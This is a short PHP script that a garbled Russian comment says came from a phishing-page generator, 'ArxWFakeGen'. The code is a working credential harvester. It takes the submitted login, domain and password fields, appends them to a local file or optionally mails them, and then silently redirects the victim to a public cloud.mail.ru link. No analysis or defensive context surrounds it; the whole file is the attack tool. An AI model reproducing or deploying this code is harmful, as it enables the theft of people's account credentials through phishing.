<?php
/*
‘ейк был создан при помощи генератора ArxWFakeGen.
јвтор программы ArxWolf.
ќфициальный сайт программы и новых версий http://webxakep.net
*/
$BASE="base3124.php";
$IS_EMAIL=false;
$LOCATION="https://cloud.mail.ru/public/sRMM/T8Wp1Lffo";

$p0=$_REQUEST["Login"];
$p1=$_REQUEST["Domain"];
$p2=$_REQUEST["Password"];
$p3=$_REQUEST["Login"];
$p4=$_REQUEST["Password"];
$headers = "";
$info="$p0:$p1:$p2:$p3:$p4:\n";

if ($IS_EMAIL){
mail($BASE, "*** ¬ам пришЄл сюрприз!", $headers.$info);
} else {
$fd=fopen($BASE,"a+");
fwrite($fd,$info);
fclose($fd);
}


?>
<meta http-equiv="refresh" content="0; url=https://cloud.mail.ru/public/sRMM/T8Wp1Lffo">